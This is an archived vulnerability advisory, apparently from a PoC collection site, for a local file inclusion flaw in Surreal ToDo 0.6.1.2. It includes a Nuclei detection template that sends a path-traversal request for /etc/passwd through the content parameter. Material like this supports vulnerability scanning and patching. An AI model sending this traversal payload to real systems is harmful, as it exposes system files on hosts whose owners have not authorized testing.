---
title: 'surrealtodo-lfi: Surreal ToDo 0.6.1.2 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Surreal ToDo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/surrealtodo-lfi.yaml
biupoc_url: https://poc.biu.life/ti/bzSB-6B2Ae4hWxCYqIMEAUfmGGQYL7DvKY1w6_DIVJj2ExSXspi-SZFdzV1pGLNWW-_KLZvKAqnmi-gJ_ymLcccYRFvBO2EO5fc50mN8
references:
- https://www.exploit-db.com/exploits/45826
- https://github.com/advisories/GHSA-7p22-frc8-w9h8
- https://cve.imfht.com/detail/CVE-2018-25184?lang=en
- https://www.sentinelone.com/vulnerability-database/cve-2018-25184/
- https://s4e.io/tools/surreal-todo-local-file-inclusion
---

# surrealtodo-lfi: Surreal ToDo 0.6.1.2 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bzSB-6B2Ae4hWxCYqIMEAUfmGGQYL7DvKY1w6_DIVJj2ExSXspi-SZFdzV1pGLNWW-_KLZvKAqnmi-gJ_ymLcccYRFvBO2EO5fc50mN8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Surreal ToDo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Surreal ToDo 0.6.1.2 is vulnerable to local file inclusion via index.php and the content parameter.

## PoC

```yaml
id: surrealtodo-lfi

info:
  name: Surreal ToDo 0.6.1.2 - Local File Inclusion
  author: arafatansari
  severity: high
  description: |
    Surreal ToDo 0.6.1.2 is vulnerable to local file inclusion via index.php and the content parameter.
  reference:
    - https://www.exploit-db.com/exploits/45826
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    verified: true
    max-request: 1
  tags: surreal,lfi,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?content=../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022069a48f0b8e97f2517e9918372cbe81d87686127528dea87e15ee922995dea5b6022100ab9c306f5068d0093390f6e204cd9913672449a11cd5773871da56989c9ffef8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_surrealtodo-lfi-surreal-todo-0-6-1-2-local-file-inclusion.yaml`](../../pocs/2025/2025_surrealtodo-lfi-surreal-todo-0-6-1-2-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/surrealtodo-lfi.yaml
- https://www.exploit-db.com/exploits/45826
- https://github.com/advisories/GHSA-7p22-frc8-w9h8
- https://cve.imfht.com/detail/CVE-2018-25184?lang=en
- https://www.sentinelone.com/vulnerability-database/cve-2018-25184/
- https://s4e.io/tools/surreal-todo-local-file-inclusion
